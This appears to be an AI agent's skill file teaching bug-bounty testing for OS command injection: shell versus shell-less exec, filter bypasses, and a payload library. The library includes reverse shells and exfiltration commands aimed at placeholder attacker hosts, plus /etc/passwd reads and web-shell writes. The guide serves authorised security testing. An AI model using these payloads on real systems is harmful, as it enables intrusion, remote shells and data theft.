---
name: bb-command-injection
description: "OS command injection: metacharacter and argument injection, filter bypass."
---

# OS Command Injection — Bug Bounty Skill

## Overview

Command injection happens when untrusted input reaches a process-spawning API in a way that lets a
**shell** interpret it. A shell treats `;`, `|`, `&`, backticks, `$( )` and newlines as syntax, so
input carrying them can chain, substitute, or replace the intended command.

**The single fact that decides whether the class exists: is a shell in the loop?**

- A call that **composes a string and hands it to a system shell** (`system`, `os.system`,
  `Runtime.exec` with a single string, `shell=True`, `exec` in a shell context) **is injectable**.
- A **direct exec** that passes a fixed program and a *separate argument vector*, with no shell
  (`execve`, `subprocess.run([...])`, `ProcessBuilder` with a list) is **not**, because the arguments
  are delivered as data.

Find command injection by locating every spawn, deciding whether it goes through a shell, and tracing
whether untrusted input reaches the **command portion** of a shell-interpreted call.

A shell-less exec can still be vulnerable to **argument injection** — an attacker-controlled argument
starting with `-` changing a program's behaviour. That is a separate concern with a separate fix; do not
conflate the two in a report.

## Techniques & Methodology

### 1. Establish whether a shell is in the loop

For each spawn, classify it:

- Shell in the loop: a system-style call, a shell-mode flag (`shell=True`, `exec()` with a string), or a
  single composed command string.
- No shell: a fixed program with a separate argument vector.

This is the false-positive killer — a shell-less exec does not interpret metacharacters.

### 2. Trace untrusted input to the command portion

Follow request parameters, headers, filenames, and stored fields into the spawn. The key question is
whether the input lands in **the command itself** or only in an **argument**. Input concatenated into a
shell command string is the vector; confirm it is attacker-controlled and not fully fixed by the code.

Input sources that are easy to forget:

- Filenames and uploaded-file names passed to a conversion or compression command.
- Headers reflected into a diagnostic or ping command.
- Stored fields later used in a scheduled job or report command.
- A "run this tool with these options" admin feature.
- Templated report or export generators that shell out.

### 3. Prove the class with an inert command

Never fire a destructive payload. The correct first proof is side-effect-free:

```
; echo <MARKER>
& echo <MARKER>
| echo <MARKER>
`echo <MARKER>`
$(echo <MARKER>)
%0a echo <MARKER>
```

Then a **fixed delay** as a timing confirmation when nothing is reflected:

```
; sleep 10
& ping -c 10 127.0.0.1
$(sleep 10)
```

And an **OOB callback** when both output and timing are unavailable:

```
; nslookup <MARKER>.COLLABORATOR.tld
; curl http://COLLABORATOR.tld/$(whoami)
```

### 4. Try the separator and encoding variants

A filter often blocks one separator rather than the concept. Work through:

```
;        |        ||        &        &&        %0a        %0d%0a
`cmd`    $(cmd)   ${IFS}     $IFS$9    %09        newline
```

`${IFS}` (internal field separator) is valuable when spaces are filtered, and a newline is often missed
by a filter that only blocks semicolons and pipes.

**When the space itself is the blocked character**, there are four independent ways around it — worth
working in order because they fail differently:

```
cat</etc/passwd                  # < as a redirection, replacing the space
{cat,/etc/passwd}                # brace expansion inserts the space
cat$IFS/etc/passwd               # the IFS variable expands to whitespace
X=$'\x20'&&cat${X}/etc/passwd    # a hex-encoded space assigned to a variable
```

The `$'\x20'` form is the most robust against a filter that blocks `$IFS` specifically — it *builds* the
space at runtime rather than relying on a variable the filter may know by name.

**Windows and legacy stacks have their own sinks.** An ASP/ASP.NET page that composes a command and hands
it to `WScript.Shell` is injectable exactly like a Unix `system()` call:

```vbscript
szCMD = "type C:\logs\" & Request.Form("FileName")
Set oShell = Server.CreateObject("WScript.Shell")
oShell.Run szCMD
```

```
FileName = foo.txt & whoami > C:\inetpub\wwwroot\out.txt
```

Note the platform's separator is `&`, not `;` — test the shell syntax of the actual host rather than
assuming POSIX.

### 5. Blind injection needs a channel

When nothing is reflected and no OOB path exists, an injection can still be real. Use:

- **Timing** — a command that sleeps a measurable, consistent duration.
- **OOB DNS/HTTP** — the most reliable, and it also confirms the executing user.

If neither is available, you have an unconfirmable suspicion — say so honestly rather than reporting it
as confirmed.

### 6. Consider the shell-less argument-injection variant separately

An exec that passes a fixed program with a user-controlled argument can still be exploitable when the
attacker can supply a flag. Test for arguments beginning with `-` where a value is expected
(`--config`, `-o`, `--output`), which can change a tool's behaviour, write to an attacker-chosen path, or
turn a converter into a file read. Report it as argument injection, not command injection.

### 7. Check the defence that holds

- The spawn uses an **argument vector with no shell**.
- Input is validated against a strict allowlist (not escaped into a shell string).
- A subprocess runs with least privilege, in a sandbox, with no network reach.

A shell-escape function is only a defence for the specific shell and quoting context it was written for;
the durable fix is removing the shell.

## Payload / Script Library

Inert proofs, in order of preference:

```
; echo <MARKER>
& echo <MARKER>
| echo <MARKER>
`echo <MARKER>`
$(echo <MARKER>)
%0a echo <MARKER>
```

Timing confirmations:

```
; sleep 10
& ping -c 10 127.0.0.1
$(sleep 10)
```

OOB confirmations:

```
; nslookup <MARKER>.COLLABORATOR.tld
; curl http://COLLABORATOR.tld/$(whoami)
```

Separator and whitespace variants:

```
;    |    ||    &    &&    %0a    %0d%0a
`cmd`    $(cmd)    ${IFS}    $IFS$9    %09
```

Space-bypass family (when the space character itself is filtered):

```
cat</etc/passwd
{cat,/etc/passwd}
cat$IFS/etc/passwd
X=$'\x20'&&cat${X}/etc/passwd
```

OOB exfiltration carrying command output, both platforms:

```bash
# Linux
; curl http://COLLABORATOR.tld/`whoami`
; wget http://COLLABORATOR.tld/$(id | base64)
```

```bash
# Windows
& powershell -c "Invoke-WebRequest http://COLLABORATOR.tld/$(whoami)"
```

Reverse shells (confirm the executing user before choosing one):

```bash
; bash -i >& /dev/tcp/ATTACKER/4444 0>&1
; bash -c 'bash -i >& /dev/tcp/ATTACKER/4444 0>&1'
; python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("ATTACKER",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'
```

Argument-injection probes (shell-less exec, fixed program):

```
--config=/attacker/controlled
-o /var/www/html/shell.php
--output=/path/attacker/controls
-@/etc/passwd
```

## Tools

- **Burp Suite** — Repeater for the separator matrix; Intruder to sweep a parameter with the payload set.
- **An OOB listener** — the most reliable confirmation when output is not reflected.
- **A timing harness** — send the same request several times and measure variance before claiming a
  time-based finding.
- **`commix`** — automated command-injection detection and exploitation, useful as a second opinion.
- **A proxy history grep** — for parameters named like filenames, hosts, or tool options, which are the
  inputs most often passed to a spawn.

## Testing Checklist

- [ ] Enumerate every feature that shells out (conversions, exports, diagnostics, pings, reports, jobs).
- [ ] For each, determine whether a shell is in the loop.
- [ ] Trace untrusted input to the command portion, not just to an argument.
- [ ] Test each separator and the whitespace-bypass variants (`${IFS}`, newline, tab).
- [ ] Confirm with an inert command first, never a destructive one.
- [ ] Use timing when output is not reflected; use OOB when neither is.
- [ ] Test filenames and uploaded-file names passed to a spawn.
- [ ] Test headers that reach a diagnostic command.
- [ ] Test stored fields used by a scheduled job.
- [ ] Check for argument injection separately on shell-less execs.

## Notes & Edge Cases

- **A shell-less exec is not command injection.** `subprocess.run([...])` with a separate argument vector
  delivers arguments as data. Reporting it as command injection will be disputed — check the spawn mode
  first.
- **Argument injection is a real but different bug.** A shell-less exec with an attacker-controlled flag
  can still be exploitable; name it accurately.
- **Prove with an inert command.** A destructive payload on someone's production host is out of scope
  regardless of authorisation for the finding.
- **A filter on one separator is not a filter.** Work the full set, and check `${IFS}` and newlines
  specifically, since semicolon-and-pipe blockers are the most common and the most incomplete.
- **Blind injection is still real.** If you can only get a timing difference or an OOB callback, that is
  a confirmed finding — do not inflate it to "RCE with output" in the write-up.
- **The executing user determines the severity.** A shell as an unprivileged service account is very
  different from one as root — use `whoami`/`id` in an OOB payload to establish which, if authorised.
- **Filenames are the most under-tested input.** Anything passed to a conversion, compression or
  transcoding command is a strong candidate.
- **Escaping is context-dependent and fragile.** If the fix offered is a shell-escape function rather
  than removing the shell, note that it only holds for the specific quoting context.
- **Test on non-production hosts.** A confirmed case runs commands on the server; an accidental
  destructive command is a serious incident, not just a bad test.
